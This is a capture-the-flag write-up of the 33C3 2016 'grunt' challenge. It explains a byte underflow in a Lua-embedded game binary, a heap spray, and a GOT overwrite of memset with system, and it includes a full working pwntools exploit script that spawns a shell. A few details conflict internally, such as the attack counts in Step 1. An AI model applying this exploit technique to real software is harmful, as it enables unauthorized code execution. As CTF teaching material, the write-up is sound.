# Grunt Writeup

## Challenge Information
- **Competition:** 33C3 CTF 2016
- **Category:** pwn (linux, lua)
- **Points:** 250
- **Description:** "Pokepwn this! nc target 1337"
- **Original Writeup:** https://github.com/murmus/ctf/tree/master/events/33c3ctf/grunt (by Murmus / Mammon Machine)

## Overview

The challenge is a **Lua sandbox escape** via a Pokémon-themed battle game. The binary (`grunt`) is a 64-bit ELF that embeds a **Lua 5.3.3** interpreter with custom C bindings registered under the global table `pokemon`. The user submits a Lua script (read from stdin) that is loaded and executed via `luaL_loadstring` + `lua_pcallk`. The script's return value is printed.

The vulnerability is a **byte underflow in the `incapacitate` attack handler** that leads to an out-of-bounds read/write primitive, which is then used to overwrite the `memset` GOT entry with `system` and trigger a shell.

## Binary Analysis

### Protections
- 64-bit ELF, dynamically linked, **not stripped**
- Stack canary enabled (`__stack_chk_fail`)
- NX enabled
- No PIE (fixed addresses)
- No RELRO on `.got.plt` (GOT is writable)

### Key Addresses
- `memset@plt` → `0x400fc0` (GOT entry at `0x626098`)
- `memset` GOT entry → `0x626098`
- NPC Pokémon name array → `0x6261a0`
- NPC Pokémon attack table → `0x6261f0`
- Lua `pokemon` binding table → `0x41b580`

### Pokémon Struct (0x20 bytes, allocated as Lua userdata)

```
Offset  Size  Field
0x00    4     hp            (int32, initial = 100 = 0x64)
0x04    1     attack_count  (uint8, number of attacks)
0x05    3     (padding)
0x08    8     name          (char*, pointer to malloc'd 0xFF-byte buffer)
0x10    4     attacks[0]    (int32, index into Lua registry for attack callback)
0x14    4     attacks[1]
0x18    4     attacks[2]
0x1C    4     (padding to 0x20)
```

Attacks are accessed via the formula: `pokemon_struct + (index + 4) * 4` (i.e., `attacks[i]` is at offset `0x10 + i*4`).

### NPC Pokémon
Four built-in NPCs: `Lukachu`, `Hannobat`, `Andyball`, `Airmackly`. Each has predefined attacks. The relevant ones:
- **Airmackly**: has an `incapacitate` attack
- **Andyball**: has an `amnesia` attack

### Attack Types (dispatch table at `0x41b650`)
| Index | Name          | Handler  | Effect |
|-------|---------------|----------|--------|
| 0     | AMNESIA       | 0x4020a0 | Calls `memset(defender->name, 0, 0xFF)` |
| 1     | TROUTSLAP     | 0x402121 | Deals 0x17 damage |
| 2     | INCAPACITATE  | 0x402180 | Removes last attack (decrements `attack_count`) |

### C Binding Functions (Lua `pokemon` table)
| Function | Description |
|----------|-------------|
| `new(name)` | Creates a Pokémon userdata (0x20 bytes), allocates 0xFF-byte name buffer |
| `addAttack(p, [func])` | Adds an attack callback to a Pokémon |
| `getName(p)` | Returns the name string |
| `setName(p, name)` | Calls `strncpy(p->name, name, strlen(name))` — writes to wherever `p->name` points |
| `fight(attacker, npc_name)` | Runs a battle: alternates turns between attacker and NPC |
| `doDamage(p, amount)` | Subtracts `amount` from `p->hp` |
| `duplicateAttack(p)` | Duplicates the last attack into the next slot |
| `swapAttack(p, i, j)` | Swaps `attacks[i]` and `attacks[j]` |
| `getAttack(p, i)` | Returns `attacks[i]` as a number |

## The Vulnerability: INCAPACITATE Byte Underflow

The `incapacitate` handler at `0x402180` does:

```c
// INCAPACITATE handler — NO bounds check on attack_count!
printf("%s uses INCAPACITATE!\n", attacker->name);
target->attack_count--;                          // decrement (byte: 0 → 0xFF!)
int idx = target->attack_count;
target->attacks[idx] = 0;                         // OOB write (idx can be 0xFF)
```

**The bug:** There is no check that `attack_count > 0` before decrementing. If `attack_count` is `0` (uint8), decrementing wraps to `0xFF` (255). This has two consequences:

1. `attack_count` becomes `0xFF`, so `getAttack` and `swapAttack` (which check `0 <= index < attack_count`) allow **out-of-bounds access** to indices 0–254 — reading/writing memory far beyond the 0x20-byte struct.

2. The `attacks[0xFF]` write zeroes out memory at `pokemon + (0xFF + 4) * 4 = pokemon + 0x40C`.

### Triggering the Underflow

To get `attack_count` from 1 → 0 → 0xFF, we need the opponent to use `incapacitate` **twice** on a Pokémon that has exactly **1 attack**. We achieve this by modifying Airmackly to have **2 incapacitate attacks** using a custom attack callback:

```lua
c = function(pz)
    pokemon.doDamage(pz, 15)          -- deal some damage
    pokemon.swapAttack(pz, 0, 1)     -- swap attacks 0 and 1
    pokemon.duplicateAttack(pz)      -- duplicate last attack → now has 2 incapacitate
end
pokemon.addAttack(p, c)              -- add this as p's only attack
pokemon.fight(p, "Airmackly")        -- fight: c modifies Airmackly, then Airmackly
                                     -- uses incapacitate twice on p (1→0→0xFF)
```

Since Airmackly is a static global NPC, the modification persists. Every subsequent fight against Airmackly also causes the underflow (Airmackly still has 2 incapacitate attacks).

## Exploit Strategy

### Step 1: Trigger the underflow on many Pokémon (heap spray)

Create 100 Pokémon, each with 0xFF attacks, with predictable HP values and name strings containing the `memset` GOT address (`0x626098`):

```lua
for i = 1, 100 do
    ps[i] = pokemon.new(string.char(0x98, 0x60, 0x62, 0x00))  -- name = bytes of 0x626098
    pokemon.doDamage(ps[i], -7654321 - i)   -- set HP to ~7654322+i (predictable magic value)
    pokemon.addAttack(ps[i])                -- add 1 default attack
    pokemon.fight(ps[i], "Airmackly")       -- underflow: attack_count 1→0→0xFF
end
```

### Step 2: Scan OOB memory for magic values

With `attack_count = 0xFF`, `getAttack(ps[i], j)` can read from `ps[i] + (j+4)*4` for `j = 0..250`. This reads memory beyond each Pokémon struct into adjacent heap objects. We scan for two magic values:

- **`0x626098` (6447256)** — the `memset` GOT address, planted via name strings
- **HP value in range `[7654398, 7654498]`** — a predictable HP from another Pokémon, identifying its index `d = hp - 7654398`

When both are found, index `b+2` (8 bytes after the HP field) corresponds to that Pokémon's `name` pointer.

### Step 3: Overwrite memset GOT with system

```lua
-- Swap: GOT address (index a) <-> ps[d]'s name pointer (index b+2)
pokemon.swapAttack(ps[i], a, b + 2)

-- Now ps[d]->name points to 0x626098 (memset GOT entry)
-- Read memset's runtime address from the GOT
e = pokemon.getName(ps[d])           -- reads 8 bytes at 0x626098 = memset@libc
f = fromSt(e) - 0x12c9f0            -- compute system@libc (offset depends on libc version)
g = toSt(f)                          -- convert to 6-byte string

-- Write system's address INTO the GOT entry
pokemon.setName(ps[d], g)            -- strncpy(0x626098, system_bytes, 6) → GOT overwritten!
```

`setName` calls `strncpy(p->name, new_name, len)`. Since `p->name` now points to `0x626098`, this writes `system`'s address directly into the `memset` GOT entry.

### Step 4: Trigger system("/bin/sh")

```lua
pokemon.fight(p, "Andyball")   -- p has name "/bin/sh"
```

Andyball uses **AMNESIA** on `p`, which calls `memset(p->name, 0, 0xFF)`. Since `memset`'s GOT entry now points to `system`, this becomes `system("/bin/sh")` → **shell!**

## Full Exploit Script

```python
from pwn import *

s = process("./grunt")

script = '''
p = pokemon.new("/bin/sh");
c = function (pz)
 pokemon.doDamage(pz,15);
 pokemon.swapAttack(pz,0,1)
 pokemon.duplicateAttack(pz)
end

pokemon.addAttack(p,c);

pokemon.fight(p,"Airmackly");

q = function(a)
end

ps = {}

for i=1,100,1
do
    ps[i] = pokemon.new(string.char(0x98,0x60,0x62,0))
    pokemon.doDamage(ps[i], -7654321-i)
    pokemon.addAttack(ps[i])
    pokemon.fight(ps[i], "Airmackly")
end

fromSt = function(a)
    out = 0
    for i=1,8,1
    do
        if string.byte(a,i) then
            out = out + (string.byte(a,i)<<(8*(i-1)))
        end
    end
    return out
end
toSt = function(a)
    out = ""
    for i=1,6,1
    do
        out = out .. string.char((a>>(8*(i-1)))&0xff)
    end
    return out
end
for i=1,100,1
do
    a = -1
    b = -1
    for j=0,250,1
    do
        c = pokemon.getAttack(ps[i],j)
        if c == 6447256 then
            a = j
        end
        if c >= 7654398 and c <= 7654498 then
            b = j
            d = c-7654398
        end
        if a ~= -1 and b ~= -1 then
            pokemon.swapAttack(ps[i], a, b+2)
            e = pokemon.getName(ps[d])
            f = fromSt(e)-0x12c9f0
            g = toSt(f)
            pokemon.setName(ps[d],g)
            pokemon.fight(p,"Andyball")
            return f
        end
    end
end
'''

script += "\x00" * (0x1000 - len(script) - 1)

s.sendline(script)
s.interactive()
```

## Notes

- The offset `0x12c9f0` (difference between `memset` and `system` in libc) is **libc-version specific**. You must determine the correct offset for the target's libc (e.g., using `readelf -s libc.so | grep -E 'memset|system'`).
- The exploit uses a **heap spray + scan** approach because the Lua heap layout is non-deterministic. Spraying 100 Pokémon with 0xFF attacks increases the chance of finding the magic values in OOB memory.
- The `getAttack` bounds check allows indices `0..254` (since `attack_count = 0xFF = 255`), but `swapAttack` has **no bounds check at all** when `attack_count > 2`.
- The script is padded to 0x1000 bytes with null bytes — the binary reads a fixed-size buffer from stdin.
- The original exploit was tested locally and may need adjustment for remote targets (different libc, different heap layout).